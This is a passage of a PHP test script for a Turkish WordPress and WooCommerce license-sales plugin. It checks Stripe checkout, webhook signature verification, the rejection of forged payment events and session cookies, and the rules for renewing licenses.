    $event = json_encode(['type' => 'checkout.session.completed', 'data' => ['object' => ['object' => 'checkout.session', 'id' => 'cs_test_sahte0001', 'client_reference_id' => $o['id'], 'payment_status' => 'paid', 'status' => 'complete', 'amount_total' => 499000, 'currency' => 'try']]]);
    $stripe = Checkout::stripeWebhookReply($event, 't=' . time() . ',v1=' . hash_hmac('sha256', time() . '.' . $event, 'whsec_...'))[0];
    WpStubs::$admin = true;
    ob_start();
    Checkout::plansPage();
    $page = (string) ob_get_clean();
    echo json_encode(['providers' => array_keys(Checkout::providers()), 'ok' => Checkout::paytrReply($forged) === 'OK', 'stripe' => $stripe, 'status' => $orders->find($o['id'])['status'],
        'warned' => str_contains($page, '<strong>Stripe kapalı:</strong>') && str_contains($page, 'pk_')]);
    PHP;
$script = tempnam(sys_get_temp_dir(), 'vk-wp');
file_put_contents($script, $sample);
$out = json_decode((string) shell_exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($script) . ' ' . escapeshellarg(__DIR__ . '/wp-stubs.php')), true);
unlink($script);
check($out === ['providers' => [], 'ok' => false, 'stripe' => 503, 'status' => 'pending', 'warned' => true], 'WordPress: wp-config\'de örnek değer ("...", "your-api-key", "sk_live_...") kalmış sağlayıcı kapalıdır; o değerle imzalanmış sahte PayTR bildirimi ve Stripe olayı sipariş ödetmez, yönetici uyarılır (' . json_encode($out) . ')');

// ---------------- 1.6.0: Stripe, WordPress katmanı (sabitler süreç başınadır: ayrı süreç)
$stripeSite = <<<'PHP'
    <?php
    require $argv[1];
    use Vernuko\License\{Checkout, Orders, Plugin, WpDb};
    const KEY = 'sk_test_51VernukoTestKey0000';
    const WHSEC = 'whsec_VernukoTestWebhookSecret00';
    function wp_redirect(string $url): bool
    {
        $GLOBALS['redirected'] = $url;
        return true;
    }
    $pdo = WpStubs::boot(['VERNUKO_STRIPE_SECRET_KEY' => KEY, 'VERNUKO_STRIPE_WEBHOOK_SECRET' => WHSEC]);
    update_option('vernuko_plans', ['yillik' => ['name' => 'Yıllık lisans', 'price_kurus' => 299900, 'devices' => 1, 'days' => 365]]);
    update_option('vernuko_sales_settings', ['buy_url' => 'https://site.test/satin-al/', 'licenses_url' => 'https://site.test/lisanslarim/']);
    $orders = new Orders(new WpDb($GLOBALS['wpdb']), Plugin::issuer());
    $plan = Checkout::plans()['yillik'];
    $form = ['name' => 'Ali Veli', 'email' => 'ali@example.com', 'phone' => '0532 123 45 67', 'address' => 'Cd. 1', 'city' => 'İzmir'];
    $status = static fn (string $id): ?string => $pdo->query('SELECT status FROM wp_vernuko_orders WHERE id = ' . $pdo->quote($id))->fetchColumn() ?: null;
    $session = static fn (string $orderId, string $paid, string $state, int $total = 299900, string $sid = 'cs_test_a1B2c3D4e5F6g7H8'): array =>
        ['id' => $sid, 'object' => 'checkout.session', 'client_reference_id' => $orderId, 'payment_status' => $paid, 'status' => $state, 'amount_total' => $total, 'currency' => 'try', 'payment_intent' => 'pi_3VernukoTest'];
    $event = static fn (array $s, string $type = 'checkout.session.completed'): string => json_encode(['id' => 'evt_1', 'type' => $type, 'data' => ['object' => $s]]);
    $sign = static fn (string $payload, string $secret = WHSEC): string => 't=' . time() . ',v1=' . hash_hmac('sha256', time() . '.' . $payload, $secret);
    $toAdmin = static fn (): int => count(array_filter(WpStubs::$mails, static fn (array $m) => $m['to'] === 'yonetici@site.test'));
    $toCustomer = static fn (): array => array_values(array_filter(WpStubs::$mails, static fn (array $m) => $m['to'] === 'ali@example.com'));
    $out = ['providers' => Checkout::providers(), 'test' => Checkout::testProviders()];

    // The webhook
    Checkout::routes();
    $known = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
    $orders->setProviderToken($known['id'], 'cs_test_a1B2c3D4e5F6g7H8');
    $payload = $event($session($known['id'], 'paid', 'complete'));
    $r = WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(headers: ['stripe_signature' => $sign($payload, 'whsec_BaskaBirSir0000000000')], body: $payload));
    $out['forged'] = [$r->status, $status($known['id'])];
    $r = WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(body: $payload));
    $out['unsigned'] = [$r->status, $status($known['id'])];
    $GLOBALS['wpdb']->down = true;
    $log = tempnam(sys_get_temp_dir(), 'vk-log');
    ini_set('error_log', $log);
    $r = WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(headers: ['stripe_signature' => $sign($payload)], body: $payload));
    ini_restore('error_log');
    unlink($log);
    $GLOBALS['wpdb']->down = false;
    $out['db_down'] = [$r->status, $r->data['code'] ?? null, $status($known['id'])];
    $r = WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(headers: ['stripe_signature' => $sign($payload)], body: $payload));
    $mail = $toCustomer();
    $out['paid'] = [$r->status, $r->data, $status($known['id']), count($mail), isset($mail[0]) && str_contains($mail[0]['body'], 'VRNK-'), $toAdmin(), count(WpStubs::$requests)];
    WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(headers: ['stripe_signature' => $sign($payload)], body: $payload));
    $out['repeat_mails'] = count($toCustomer());
    // Another payment of the same Stripe account (a payment link, another shop): acknowledged, nothing done
    $foreign = $event($session('', 'paid', 'complete') + ['client_reference_id' => null]);
    $r = WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(headers: ['stripe_signature' => $sign($foreign)], body: $foreign));
    $refund = json_encode(['type' => 'charge.refunded', 'data' => ['object' => ['object' => 'charge']]]);
    $r2 = WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(headers: ['stripe_signature' => $sign($refund)], body: $refund));
    $out['foreign'] = [$r->status, $r->data['handled'], $r2->status, $r2->data['handled'], $toAdmin()];
    // "Paid" for an order this site no longer has: acknowledged, written down, the admin is told once
    $ghost = $event($session('VK0123456789ABCDEF0123', 'paid', 'complete'));
    $r = WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(headers: ['stripe_signature' => $sign($ghost)], body: $ghost));
    WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(headers: ['stripe_signature' => $sign($ghost)], body: $ghost));
    $out['ghost'] = [$r->status, $toAdmin(), count(Plugin::issuer()->auditLines([Orders::UNMATCHED], time() - 60)) >= 1];
    // The page expired unpaid
    $left = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
    $orders->setProviderToken($left['id'], 'cs_test_left0001');
    $gone = $event($session($left['id'], 'unpaid', 'expired', 299900, 'cs_test_left0001'), 'checkout.session.expired');
    $r = WpStubs::rest('vernuko/v1/pay/stripe', new WP_REST_Request(headers: ['stripe_signature' => $sign($gone)], body: $gone));
    $out['expired'] = [$r->status, $status($left['id'])];

    // The order page: back from Stripe's page the result is asked from Stripe, not read from the address
    WpStubs::$mails = [];
    WpStubs::$requests = [];
    $back = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
    $orders->setProviderToken($back['id'], 'cs_test_back0001');
    $asked = [];
    WpStubs::$http = static function (string $method, string $url, array $args) use (&$asked, &$answer) {
        $asked[] = [$method, $url, $args['headers']['Authorization'] ?? ''];
        return [200, json_encode($answer)];
    };
    $answer = $session($back['id'], 'unpaid', 'open', 299900, 'cs_test_back0001');
    $_GET = ['vernuko_order' => $back['id'], 'durum' => 'ok'];
    $page = Checkout::checkoutShortcode([]);
    $out['return_unpaid'] = [$status($back['id']), str_contains($page, 'doğrulanıyor'), !str_contains($page, 'Ödemeniz alındı'), $asked];
    $_GET = ['vernuko_order' => $back['id'], 'durum' => 'iptal'];
    $page = Checkout::checkoutShortcode([]);
    $out['cancelled'] = [str_contains($page, 'Ödeme tamamlanmadı'), str_contains($page, 'paket=yillik') && str_contains($page, 'Yeniden dene'), !str_contains($page, 'vernuko_order='), count($asked)];
    WpStubs::$transients = [];
    $answer = $session($back['id'], 'paid', 'complete', 299900, 'cs_test_back0001');
    $_GET = ['vernuko_order' => $back['id'], 'durum' => 'ok'];
    $page = Checkout::checkoutShortcode([]);
    $out['return_paid'] = [$status($back['id']), str_contains($page, 'Ödemeniz alındı'), count($toCustomer()), count($asked)];
    Checkout::checkoutShortcode([]);
    $out['paid_not_asked_again'] = count($asked);
    $_GET = [];

    // The daily job: paid at Stripe, the customer closed the tab, no webhook arrived
    Checkout::boot();
    WpStubs::$mails = [];
    $lost = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
    $orders->setProviderToken($lost['id'], 'cs_test_lost0001');
    $pdo->exec('UPDATE wp_vernuko_orders SET created_at = ' . (time() - 2 * 3600) . ' WHERE id = ' . $pdo->quote($lost['id']));
    $fresh = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
    $orders->setProviderToken($fresh['id'], 'cs_test_fresh0001');
    $asked = [];
    $answer = $session($lost['id'], 'paid', 'complete', 299900, 'cs_test_lost0001');
    do_action(Checkout::CRON_HOOK);
    $out['daily'] = [$status($lost['id']), $status($fresh['id']), count($toCustomer()), array_column($asked, 1)];

    // Admin pages
    WpStubs::$admin = true;
    ob_start();
    Checkout::ordersPage();
    $page = (string) ob_get_clean();
    ob_start();
    Checkout::plansPage();
    $plans = (string) ob_get_clean();
    $out['admin'] = [str_contains($page, "Stripe'a sor"), !str_contains($page, 'iyzico'), str_contains($plans, 'vernuko/v1/pay/stripe') && str_contains($plans, 'checkout.session.completed') && str_contains($plans, 'açık.'),
        str_contains($plans, '<strong>Stripe deneme modunda:</strong>'), !str_contains($plans, 'PayTR mağaza panelinde'), !str_contains($plans . $page, KEY) && !str_contains($plans . $page, WHSEC)];

    // The purchase form: the customer is sent to Stripe's page and the session is kept with the order
    register_shutdown_function(static function () use (&$out, $pdo, &$asked): void {
        $row = $pdo->query("SELECT provider, provider_token, status, amount FROM wp_vernuko_orders ORDER BY rowid DESC LIMIT 1")->fetch(PDO::FETCH_ASSOC);
        parse_str((string) ($GLOBALS['sent_body'] ?? ''), $sent);
        $out['start'] = [$GLOBALS['redirected'] ?? null, $row, $sent['success_url'] ?? null, $sent['cancel_url'] ?? null, $sent['line_items'][0]['price_data']['unit_amount'] ?? null, $sent['customer_email'] ?? null];
        $out['start'][2] = preg_replace('/VK[0-9A-F]{20}/', 'VK…', (string) $out['start'][2]);
        $out['start'][3] = preg_replace('/VK[0-9A-F]{20}/', 'VK…', (string) $out['start'][3]);
        echo json_encode($out, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    });
    WpStubs::$http = static function (string $method, string $url, array $args) {
        $GLOBALS['sent_body'] = $args['body'] ?? '';
        return [200, json_encode(['id' => 'cs_test_start0001', 'object' => 'checkout.session', 'url' => 'https://checkout.stripe.com/c/pay/cs_test_start0001'])];
    };
    $_SERVER['REQUEST_METHOD'] = 'POST';
    $_POST = ['vernuko_plan' => 'yillik', '_vknonce' => wp_create_nonce('vernuko_checkout_yillik'), 'vk_terms' => '1', 'vk_privacy' => '1', 'vk_provider' => 'stripe'];
    foreach ($form as $k => $value) {
        $_POST['vk_' . $k] = $value;
    }
    Checkout::handlePost();
    $GLOBALS['redirected'] = 'yönlendirme yok: ' . json_encode($GLOBALS['vernuko_checkout_state'] ?? null, JSON_UNESCAPED_UNICODE);
    PHP;
$script = tempnam(sys_get_temp_dir(), 'vk-wp');
file_put_contents($script, $stripeSite);
$raw = (string) shell_exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($script) . ' ' . escapeshellarg(__DIR__ . '/wp-stubs.php') . ' 2>&1');
unlink($script);
$out = json_decode($raw, true);
$bearer = 'Bearer sk_test_51VernukoTestKey0000';
$api = 'https://api.stripe.com/v1/checkout/sessions/';
check(is_array($out), 'Stripe WordPress süreci çalıştı (' . mb_substr($raw, 0, 400) . ')');
$expect = [
    'providers' => [['stripe' => 'Kredi/banka kartı (Stripe)'], 'WordPress: Stripe anahtarı yazılınca tek ödeme yöntemi Stripe\'tır'],
    'test' => [['Stripe'], 'WordPress: sk_test_ anahtarı deneme modu olarak bildirilir'],
    'forged' => [[400, 'pending'], 'Stripe webhook: başka sırla imzalanmış olay 400 alır, sipariş ödenmez'],
    'unsigned' => [[400, 'pending'], 'Stripe webhook: imzasız istek 400 alır, sipariş ödenmez'],
    'db_down' => [[500, 'server.error', 'pending'], 'Stripe webhook: veritabanı hatasında 500 (Stripe yeniden dener), iç ayrıntı yazılmaz'],
    'paid' => [[200, ['received' => true, 'handled' => true], 'paid', 1, true, 0, 0], 'Stripe webhook: imzalı ödeme olayı siparişi öder, anahtar müşteriye gider; Stripe\'a ayrıca sorulmaz'],
    'repeat_mails' => [1, 'Stripe webhook: yinelenen olay ikinci e-posta göndermez'],
    'foreign' => [[200, false, 200, false, 0], 'Stripe webhook: hesabın bu siteye ait olmayan ödemeleri ve başka olayları onaylanır, işlem yapılmaz'],
    'ghost' => [[200, 1, true], 'Stripe webhook: sitede bulunmayan siparişin ödemesi kayda yazılır, yöneticiye bir kez bildirilir'],
    'expired' => [[200, 'failed'], 'Stripe webhook: süresi dolan ödeme sayfası siparişi başarısız yapar'],
    'return_unpaid' => [['pending', true, true, [['GET', $api . 'cs_test_back0001', $bearer]]], 'Sipariş sayfası: adresteki "durum=ok" ödeme kanıtı sayılmaz; Stripe\'a sorulur, ödenmemişse lisans yok'],
    'cancelled' => [[true, true, true, 1], 'Sipariş sayfası: Stripe\'ta vazgeçen müşteri "yeniden dene" bağlantısını görür (15 saniye içinde Stripe\'a yeniden sorulmaz)'],
    'return_paid' => [['paid', true, 1, 2], 'Sipariş sayfası: Stripe ödendi deyince sipariş ödenir, anahtar e-postayla gider'],
    'paid_not_asked_again' => [2, 'Sipariş sayfası: ödenmiş sipariş için Stripe\'a yeniden sorulmaz'],
    'daily' => [['paid', 'pending', 1, [$api . 'cs_test_lost0001']], 'günlük iş: müşterinin dönmediği ödenmiş Stripe siparişi bulunur, lisans e-postayla gider (yeni sipariş henüz sorulmaz)'],
    'admin' => [[true, true, true, true, true, true], 'Yönetici: "Stripe\'a sor" düğmesi, webhook adresi ve deneme modu uyarısı görünür; anahtarlar sayfaya yazılmaz'],
    'start' => [['https://checkout.stripe.com/c/pay/cs_test_start0001', ['provider' => 'stripe', 'provider_token' => 'cs_test_start0001', 'status' => 'pending', 'amount' => 299900],
        'https://site.test/satin-al/?durum=ok&vernuko_order=VK…', 'https://site.test/satin-al/?durum=iptal&vernuko_order=VK…', '299900', 'ali@example.com'],
        'Satın alma formu: müşteri Stripe\'ın sayfasına yönlendirilir, oturum numarası siparişte saklanır'],
];
foreach ($expect as $name => [$want, $what]) {
    check(($out[$name] ?? null) === $want, $what . ' (' . json_encode($out[$name] ?? null, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) . ')');
}

// ---------------- WooCommerce (1.7.0): renewals without an account, license orders complete themselves ----------------
$wooSite = <<<'PHP'
    <?php
    require $argv[1];
    use Vernuko\License\{Checkout, MagicLink, Plugin, Products};
    // The few pieces of WooCommerce and WordPress the shop layer touches.
    class WC_Product
    {
        public function __construct(private int $id, public array $meta, private string $price = '2999') {}
        public function get_id(): int { return $this->id; }
        public function get_parent_id(): int { return 0; }
        public function is_purchasable(): bool { return $this->price !== ''; }
        public function get_price(): string { return $this->price; }
    }
    class WC_Order
    {
        public function __construct(private int $id, private string $status = 'completed') {}
        public function get_id(): int { return $this->id; }
        public function get_order_number(): string { return (string) $this->id; }
        public function has_status(array $statuses): bool { return in_array($this->status, $statuses, true); }
    }
    final class WP_User
    {
        public function __construct(public int $ID = 0) {}
        public function exists(): bool { return $this->ID > 0; }
    }
    $GLOBALS['products'] = [];
    $GLOBALS['notices'] = [];
    $GLOBALS['user'] = 0;
    function wc_get_product(int $id): WC_Product|false { return $GLOBALS['products'][$id] ?? false; }
    function get_post_meta(int $id, string $key, bool $single = false): mixed { return $GLOBALS['products'][$id]->meta[$key] ?? ''; }
    function get_posts(array $args): array
    {
        return array_keys(array_filter($GLOBALS['products'], static fn (WC_Product $p) => ($p->meta['_vernuko_license'] ?? '') === 'yes' && ($p->meta['_vernuko_kind'] ?? '') === 'renewal'));
    }
    function wc_add_notice(string $message, string $type = 'success'): void { $GLOBALS['notices'][] = $message; }
    function wc_get_price_including_tax(WC_Product $p): float { return (float) $p->get_price(); }
    function wc_price(float $amount): string { return '<span><bdi>' . number_format($amount, 2, ',', '.') . '&nbsp;<span>TL</span></bdi></span>'; }
    function wp_strip_all_tags(string $html): string { return strip_tags($html); }
    function wc_get_cart_url(): string { return 'https://site.test/sepet/'; }
    function wp_get_current_user(): WP_User { return new WP_User($GLOBALS['user']); }

    WpStubs::boot();
    update_option('vernuko_sales_settings', ['licenses_url' => 'https://site.test/lisanslarim/']);
    $issuer = Plugin::issuer();
    $product = static fn (int $id, string $program, string $kind, int $days, string $price = '2999'): WC_Product =>
        $GLOBALS['products'][$id] = new WC_Product($id, ['_vernuko_license' => 'yes', '_vernuko_product' => $program, '_vernuko_kind' => $kind, '_vernuko_days' => $days, '_vernuko_devices' => 1], $price);
    $new = $product(20, 'vernuko-desktop', 'new', 365);
    $product(21, 'vernuko-desktop', 'renewal', 365);
    $product(23, 'vernuko-desktop', 'renewal', 30, '399');
    $product(25, 'vernuko-stok', 'renewal', 365);
    $product(29, 'vernuko-teknik-servis', 'renewal', 365, ''); // no price: not on sale
    $plain = $GLOBALS['products'][50] = new WC_Product(50, []);
    $out = [];

    // A paid order of licenses needs no "processing"; anything else is WooCommerce's decision
    $out['processing'] = [Plugin::needsProcessing(true, $new), Plugin::needsProcessing(true, $plain), Plugin::needsProcessing(false, $plain), Plugin::needsProcessing(true, 'x')];

    // One button per renewal period, longest first; a renewal without a price is not offered
    $out['renewals'] = [array_map(static fn (array $r) => [$r['id'], $r['label']], Plugin::renewals('vernuko-desktop')), Plugin::renewals('vernuko-teknik-servis'), Plugin::periodText(90), Plugin::periodText(45)];

    // Who may put a renewal in the cart
    $issuer->grant('wc:item:1', 'wc:7', 7, 'new', 'Standart', 1, 365, 1, null, 'Ayşe', 'ayse@example.com', null, 'woocommerce', 'vernuko-desktop');
    $guest = $issuer->orderLicenses('wc:7')[0];
    $issuer->grant('wc:item:2', 'wc:8', 8, 'new', 'Standart', 1, 365, 1, null, 'Mehmet', 'mehmet@example.com', 42, 'woocommerce', 'vernuko-desktop');
    $account = $issuer->orderLicenses('wc:8')[0];
    $try = static function (int $productId, string $licenseId, ?string $sessionEmail, int $user) use ($issuer): array {
        $_COOKIE = $sessionEmail === null ? [] : ['vk_session' => MagicLink::create($issuer->keySecret(), $sessionEmail, time())];
        $_REQUEST = ['vernuko_renew' => $licenseId];
        $GLOBALS['user'] = $user;
        $GLOBALS['notices'] = [];
        $ok = Plugin::validateRenewal(true, $productId);
        return [$ok, Plugin::cartItemData([], $productId) === ['vernuko_renew' => $licenseId], count($GLOBALS['notices'])];
    };
    $out['stranger'] = $try(21, $guest['id'], null, 0);
    $out['by_link'] = $try(21, $guest['id'], 'ayse@example.com', 0);
    $out['by_link_monthly'] = $try(23, $guest['id'], 'ayse@example.com', 0);
    $out['other_link'] = $try(21, $guest['id'], 'baskasi@example.com', 0);
    // The license list is searched by a part of the address: "se@example.com" finds "ayse@example.com" and must still not own it
    $out['similar_link'] = $try(21, $guest['id'], 'se@example.com', 0);
    $_COOKIE = ['vk_session' => MagicLink::create(str_repeat('x', 32), 'ayse@example.com', time())];
    $_REQUEST = ['vernuko_renew' => $guest['id']];
    $out['forged_link'] = Plugin::validateRenewal(true, 21);
    $out['by_account'] = $try(21, $account['id'], null, 42);
    $out['other_account'] = $try(21, $account['id'], null, 43);
    $out['account_cannot_take_guest'] = $try(21, $guest['id'], null, 42);
    $out['wrong_program'] = $try(25, $guest['id'], 'ayse@example.com', 0);
    $out['not_a_renewal'] = [Plugin::validateRenewal(true, 20), Plugin::validateRenewal(false, 20), Plugin::validateRenewal(true, 50)];
    $issuer->cancel($account['id'], true, 'test');
    $out['cancelled'] = $try(21, $account['id'], null, 42);

    // The forms on "Lisanslarım"
    $forms = Plugin::renewalForms($guest, 'btn');
    $out['forms'] = [substr_count($forms, '<form'), str_contains($forms, 'action="https://site.test/sepet/"'), str_contains($forms, 'name="add-to-cart" value="21"'), str_contains($forms, 'name="add-to-cart" value="23"'),
        str_contains($forms, 'name="vernuko_renew" value="' . $guest['id'] . '"'), str_contains($forms, 'Yenile: 1 yıl, 2.999,00 TL'), str_contains($forms, 'VRNK-'),
        Plugin::renewalForms(['id' => 'x', 'product' => 'vernuko-teknik-servis'], 'btn')];
    $_COOKIE = ['vk_session' => MagicLink::create($issuer->keySecret(), 'ayse@example.com', time())];
    $page = Checkout::licensesShortcode();
    $out['page'] = [str_contains($page, $issuer->keyFor($guest['id'])), substr_count($page, 'name="add-to-cart"'), str_contains($page, 'vk_renew_key')];
    update_option('vernuko_plans', ['yenile' => ['name' => 'Yenileme', 'kind' => 'renewal', 'price_kurus' => 299900, 'devices' => 1, 'days' => 365]]);
    update_option('vernuko_sales_settings', ['licenses_url' => 'https://site.test/lisanslarim/', 'buy_url' => 'https://site.test/satin-al/']);
    $page = Checkout::licensesShortcode();
    $out['page_own_plan'] = [substr_count($page, 'name="add-to-cart"'), str_contains($page, 'vk_renew_key')];

    // The e-mail that carries the key says so
    $issuer->grant('wc:item:3', 'wc:9', 9, 'renewal', 'Standart', 1, 365, 1, $guest['id'], 'Ayşe', 'ayse@example.com', null, 'woocommerce', 'vernuko-desktop');
    $out['mail'] = [Plugin::emailSubject('x', new WC_Order(7)), Plugin::emailHeading('x', new WC_Order(7)), Plugin::emailSubject('x', new WC_Order(9)), Plugin::emailHeading('x', new WC_Order(9)),
        Plugin::emailSubject('x', new WC_Order(99)), Plugin::emailSubject('x', new WC_Order(7, 'refunded')), Plugin::emailSubject('x', null)];
    ob_start();
    Plugin::emailKeys(new WC_Order(9), false, true);
    $renewalMail = ob_get_clean();
    ob_start();
    Plugin::emailKeys(new WC_Order(7), false, true);
    $keyMail = ob_get_clean();
    ob_start();
    Plugin::emailKeys(new WC_Order(7), true, true);
    $adminMail = ob_get_clean();
    $out['mail_body'] = [str_contains($renewalMail, 'tarihine kadar uzatıldı') && !str_contains($renewalMail, 'VRNK-'), str_contains($keyMail, $issuer->keyFor($guest['id'])), $adminMail];
    echo json_encode($out);
    PHP;
$script = tempnam(sys_get_temp_dir(), 'vk-wp');
file_put_contents($script, $wooSite);
$raw = (string) shell_exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($script) . ' ' . escapeshellarg(__DIR__ . '/wp-stubs.php') . ' 2>&1');
unlink($script);
$out = json_decode($raw, true);
check(is_array($out), 'WooCommerce süreci çalıştı (' . mb_substr($raw, 0, 400) . ')');
$expect = [
    'processing' => [[false, true, false, true], 'WooCommerce: ödenen lisans siparişi "hazırlanıyor"da beklemez; lisans olmayan ürünün kararı WooCommerce\'indir'],
    'renewals' => [[[[21, '1 yıl, 2.999,00 TL'], [23, '1 ay, 399,00 TL']], [], '3 ay', '45 gün'], 'WooCommerce: programın yenileme ürünleri uzun süreden kısaya sıralanır; fiyatsız ürün sunulmaz'],
    'stranger' => [[false, false, 1], 'Yenileme: giriş yapmamış, bağlantıyla da gelmemiş ziyaretçi sepete ekleyemez'],
    'by_link' => [[true, true, 0], 'Yenileme: Lisanslarım bağlantısıyla e-postasını kanıtlayan konuk kendi lisansını yeniler'],
    'by_link_monthly' => [[true, true, 0], 'Yenileme: aynı lisans aylık yenileme ürünüyle de yenilenir'],
    'other_link' => [[false, false, 1], 'Yenileme: başka bir e-postanın bağlantısı bu lisansı yenileyemez'],
    'similar_link' => [[false, false, 1], 'Yenileme: adresi bu lisansın adresinin parçası olan başka bir e-posta yenileyemez'],
    'forged_link' => [false, 'Yenileme: başka sırla imzalanmış oturum çerezi kabul edilmez'],
    'by_account' => [[true, true, 0], 'Yenileme: hesabıyla alan müşteri hesabından yeniler'],
    'other_account' => [[false, false, 1], 'Yenileme: başka hesap bu lisansı yenileyemez'],
    'account_cannot_take_guest' => [[false, false, 1], 'Yenileme: hesap, konuk olarak alınmış lisansı yalnızca e-posta bağlantısıyla yeniler'],
    'wrong_program' => [[false, true, 1], 'Yenileme: Stok yenilemesi Randevu lisansına uygulanmaz'],
    'not_a_renewal' => [[true, false, true], 'Yenileme denetimi yeni lisans ve lisans olmayan ürünlere karışmaz'],
    'cancelled' => [[false, true, 1], 'Yenileme: iptal edilmiş lisans sepete eklenmeden reddedilir'],
    'forms' => [[2, true, true, true, true, true, false, ''], 'Lisanslarım: her yenileme süresi için sepete gönderen bir düğme; anahtar forma yazılmaz; yenilemesi olmayan programda düğme yok'],
    'page' => [[true, 2, false], 'Lisanslarım: kendi yenileme paketi yokken mağazanın yenileme düğmeleri gösterilir'],
    'page_own_plan' => [[0, true], 'Lisanslarım: kendi yenileme paketi varsa o kullanılır'],
    'mail' => [['Vernuko lisans anahtarınız (sipariş 7)', 'Lisans anahtarınız hazır', 'Vernuko lisansınız yenilendi (sipariş 9)', 'Lisansınız yenilendi', 'x', 'x', 'x'], 'WooCommerce e-postası: anahtarı taşıyan e-postanın konusu ve başlığı bunu söyler; lisanssız ya da iade edilmiş siparişte dokunulmaz'],
    'mail_body' => [[true, true, ''], 'WooCommerce e-postası: yenilemede yeni tarih, yeni lisansta anahtar yazar; yöneticiye giden kopyada anahtar yok'],
];
foreach ($expect as $name => [$want, $what]) {
    check(($out[$name] ?? null) === $want, $what . ' (' . json_encode($out[$name] ?? null, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) . ')');
}

echo $failures === 0 ? "OK ($count kontrol)\n" : "$failures/$count BAŞARISIZ\n";
exit($failures === 0 ? 0 : 1);
